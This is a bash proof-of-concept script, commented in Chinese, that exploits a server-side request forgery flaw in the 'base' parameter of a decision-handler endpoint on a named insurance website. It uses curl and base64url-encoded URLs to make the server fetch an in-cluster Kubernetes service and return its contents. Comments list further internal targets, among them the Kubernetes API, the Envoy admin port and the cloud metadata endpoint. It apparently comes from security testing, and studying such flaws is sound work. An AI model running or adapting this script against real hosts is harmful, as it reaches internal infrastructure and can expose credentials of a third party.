#!/usr/bin/env bash
# auto-insurance.money.com /kube/decisionhandler/ base 参数 SSRF —— 内容可读型
# 用法: TARGET=auto-insurance.money.com bash decisionhandler_base_ssrf.sh <base64url 目标前缀 或 "neg">
set -u
TARGET="${TARGET:-auto-insurance.money.com}"
UA="${ARTEX_UA:-Mozilla/5.0}"
UUID="${UUID:-22269000-1111-4111-8111-000000000069}"
SLEEP="${SLEEP:-4}"

b64() { python3 -c "import base64,sys;print(base64.urlsafe_b64encode(sys.argv[1].encode()).decode().rstrip('='))" "$1"; }

req() { # $1 = base(可空)
  local base_q=""
  [ -n "${1:-}" ] && base_q="&base=$1"
  sleep "$SLEEP"
  curl -sS -A "$UA" \
    "https://${TARGET}/kube/decisionhandler/?product=auto&slideTree=default&wizsid=${UUID}&mobile=0${base_q}" \
    -o "/tmp/dh_$2.json" -w "%-6s http=%{http_code} size=%{size_download}\n" "$2"
  python3 - "$2" <<'PY'
import json,sys
p=f"/tmp/dh_{sys.argv[1]}.json"
try: d=json.load(open(p))
except Exception as e:
    print("  [not-json]",open(p,'rb').read()[:200]); raise SystemExit
r=d.get("response",{})
print("  path:",r.get("path"))
print("  treeFetchError:",r.get("treeFetchError"))
t=r.get("tree")
print("  tree:",type(t).__name__ if t is not None else "null", (str(t)[:300] if t is not None else ""))
PY
}

echo "== 0) baseline (no base) =="
req "" base
# 期望: http=200 size≈19555; path=slidetrees/auto/default.json; tree=dict

echo "== 1) negative control base=http://127.0.0.1:1/? =="
req "$(b64 'http://127.0.0.1:1/?')" neg
# 期望: http=200 size≈344; path=http://127.0.0.1:1/?/slidetrees/auto/default.json; tree=null; treeFetchError=True

echo "== 2) content-readable PoC -> in-cluster svc =="
INNER="http://decisionhandler.default.svc.cluster.local:80/?product=auto&slideTree=default&wizsid=${UUID}&mobile=0&x="
req "$(b64 "$INNER")" poc
# 期望: http=200 size≈20182; tree=dict(内部服务返回的完整 JSON) ⇒ SSRF 成立

# 其它可试内网目标（只读、低频）：
#   http://127.0.0.1:15000/server_info?x=            # Envoy admin（本例 tree:null，无监听）
#   http://127.0.0.1:3000/                          # 其它本地 HTTP
#   http://kubernetes.default.svc/api               # 需返回 JSON 对象才回显
#   http://169.254.169.254/latest/meta-data/        # 元数据多为 text/plain，可能不回显
